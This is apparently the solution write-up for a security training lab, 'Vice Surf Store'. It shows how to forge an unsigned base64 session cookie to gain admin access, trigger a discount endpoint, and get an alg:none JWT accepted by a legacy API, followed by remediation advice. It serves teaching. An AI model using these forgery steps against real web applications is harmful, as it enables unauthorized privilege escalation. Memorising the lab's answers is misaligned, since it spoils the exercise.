# Solution — Vice Surf Store

1. Sign in as `rider@example.vc` / `surf1986`; cookie `session=eyJ1c2VyIjoicmlkZXJAZXhhbXBsZS52YyIsInJvbGUiOiJ1c2VyIn0=`.
2. `echo ... | base64 -d` → `{"user":"rider@example.vc","role":"user"}` (no signature).
3. Forge: `echo -n '{"user":"rider@example.vc","role":"admin"}' | base64` → set as `session` cookie.
4. **Key 1:** `GET /admin` → "Wholesale portal key: RP{...}".
5. **Key 2 (impact):** `POST /admin/discount` (`code=SURF100`) with the forged cookie → server emits `impact.proven`.

## Bonus (JWT)
- `/api/legacy/me` with `Authorization: Bearer <b64u({"alg":"none"})>.<b64u({"sub":"export-service","role":"admin"})>.` → accepted (alg:none).
- Same token on `/api/staff/export` → `401` (alg not allowed / invalid signature): the staff export uses HS256 with a random 256-bit secret. Cracking that is a different problem (a later JWT lab, M15).

## Remediation
- Never trust client-side session data: use opaque server-side session IDs, or sign (HMAC) / encrypt cookies and verify on every request.
- Set cookie flags `HttpOnly; Secure; SameSite`.
- Pin JWT algorithms server-side; reject `none`; use a vetted library and strong secrets/keys.
- Re-check authorization against server-side state for privileged actions.
